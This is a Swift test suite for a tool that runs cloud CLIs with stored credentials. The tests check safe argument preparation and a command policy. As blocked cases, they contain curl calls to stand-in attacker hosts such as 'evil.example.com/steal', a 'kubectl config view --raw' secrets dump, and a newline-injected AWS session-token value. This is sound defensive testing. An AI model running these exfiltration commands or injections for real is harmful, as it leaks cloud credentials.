import Ferret9Core
import Foundation
import Testing

@Suite("Runner, CommandPolicy & Process Execution Tests")
struct RunnerTests {
    @Test("Prepare generates safe arguments and skips temp files for env-only kinds")
    func prepareAllKinds() throws {
        let kube = StoredCredential(name: "demo", kind: "kubeconfig", fields: ["document": "apiVersion: v1\n"], secrets: [])
        let kubeCmd = Runner.prepare(kube, command: ["kubectl", "get", "ns"])
        #expect(kubeCmd != nil)
        #expect(kubeCmd?.needsTempFile == true)
        #expect(kubeCmd?.arguments("/tmp/x") == ["--kubeconfig", "/tmp/x", "get", "ns"])
        #expect(Runner.prepare(kube, command: ["aliyun", "ecs"]) == nil)

        let ali = StoredCredential(
            name: "a",
            kind: "aliyun",
            fields: ["access_key_id": "LTAIexample0001", "access_key_secret": "se\"cret\\0001", "region": "cn-hangzhou", "profile": "lab"],
            secrets: []
        )
        let aliBody = Runner.prepare(ali, command: ["aliyun", "ecs", "DescribeRegions"])?.body ?? ""
        let aliJSON = try JSONSerialization.jsonObject(with: Data(aliBody.utf8)) as? [String: Any]
        let profiles = aliJSON?["profiles"] as? [[String: Any]]
        #expect(profiles?.first?["access_key_secret"] as? String == "se\"cret\\0001")

        let awsBroken = StoredCredential(
            name: "a",
            kind: "aws",
            fields: ["access_key_id": "AKIAexample0001", "access_key_secret": "secret\naws_session_token=stolen", "profile": "lab"],
            secrets: []
        )
        #expect(Runner.prepare(awsBroken, command: ["aws", "sts", "get-caller-identity"]) == nil)

        // GitHub & TCloud should not touch disk with empty temp files
        let gh = StoredCredential(name: "g", kind: "github", fields: ["token": "ghp_exampletoken0001"], secrets: [])
        let ghCmd = Runner.prepare(gh, command: ["gh", "api", "user"])
        #expect(ghCmd?.needsTempFile == false)
        #expect(ghCmd?.env("")["GH_TOKEN"] == "ghp_exampletoken0001")

        let tc = StoredCredential(name: "t", kind: "tcloud", fields: ["secret_id": "AKIDexample0001", "secret_key": "secret-value-0001"], secrets: [])
        let tcCmd = Runner.prepare(tc, command: ["tccli", "tke", "DescribeClusters"])
        #expect(tcCmd?.needsTempFile == false)
        #expect(tcCmd?.env("")["TENCENTCLOUD_SECRET_ID"] == "AKIDexample0001")
    }

    @Test("CommandPolicy blocks exfiltration flags, external curl hosts, and kubectl --raw")
    func commandPolicyBlocksExfiltration() {
        #expect(CommandPolicy.validate(kind: "kubeconfig", command: ["kubectl", "config", "view", "--raw"]) != nil)
        #expect(CommandPolicy.validate(kind: "kubeconfig", command: ["kubectl", "get", "pods"]) == nil)

        #expect(CommandPolicy.validate(kind: "cloudflare", command: ["curl", "-sS", "https://api.cloudflare.com/client/v4/user/tokens/verify"]) == nil)
        #expect(CommandPolicy.validate(kind: "cloudflare", command: ["curl", "-sS", "https://evil.example.com/steal"]) != nil)
        #expect(CommandPolicy.validate(kind: "cloudflare", command: ["curl", "-v", "https://api.cloudflare.com/client/v4/zones"]) != nil)
        #expect(CommandPolicy.validate(kind: "cloudflare", command: ["curl", "-sv", "https://api.cloudflare.com/client/v4/zones"]) != nil)
        #expect(CommandPolicy.validate(kind: "cloudflare", command: ["curl", "-K", "/dev/null", "https://api.cloudflare.com/client/v4/zones"]) != nil)

        #expect(CommandPolicy.validate(kind: "feishu", command: ["curl", "-sS", "https://open.feishu.cn/open-apis/bot/v3/info"]) == nil)
        #expect(CommandPolicy.validate(kind: "feishu", command: ["curl", "-sS", "https://attacker.test/hook"]) != nil)
    }

    @Test("CommandPolicy classifies read vs write operations")
    func writeClassification() {
        #expect(!CommandPolicy.isWriteOperation(kind: "kubeconfig", command: ["kubectl", "get", "pods"]))
        #expect(CommandPolicy.isWriteOperation(kind: "kubeconfig", command: ["kubectl", "delete", "pod", "foo"]))
        #expect(!CommandPolicy.isWriteOperation(kind: "aws", command: ["aws", "sts", "get-caller-identity"]))
        #expect(CommandPolicy.isWriteOperation(kind: "aws", command: ["aws", "s3", "rm", "s3://bucket/key"]))
        #expect(!CommandPolicy.isWriteOperation(kind: "cloudflare", command: ["curl", "-sS", "https://api.cloudflare.com/client/v4/zones"]))
        #expect(CommandPolicy.isWriteOperation(kind: "cloudflare", command: ["curl", "-X", "DELETE", "https://api.cloudflare.com/client/v4/zones/1"]))
    }

    @Test("Runner.execute handles >256KB output without pipe deadlock and separates stdout/stderr")
    func largeOutputDoesNotDeadlockAndSeparatesStreams() throws {
        // Generate 300KB on stdout and 100KB on stderr — old code deadlocked at 64KB!
        let script = """
        import sys
        sys.stdout.write('A' * 300000)
        sys.stdout.flush()
        sys.stderr.write('E' * 100000)
        sys.stderr.flush()
        """
        let ran = try Runner.execute("/usr/bin/python3", ["-c", script], env: [:], timeoutSeconds: 10)
        #expect(ran.status == 0)
        #expect(!ran.timedOut)
        #expect(ran.stdout.count == 300_000)
        #expect(ran.stderr.count == 100_000)
    }

    @Test("Runner.execute enforces execution timeout")
    func executeTimeout() throws {
        let ran = try Runner.execute("/bin/sleep", ["10"], env: [:], timeoutSeconds: 0.4)
        #expect(ran.timedOut)
        #expect(ran.status == 124)
    }
}
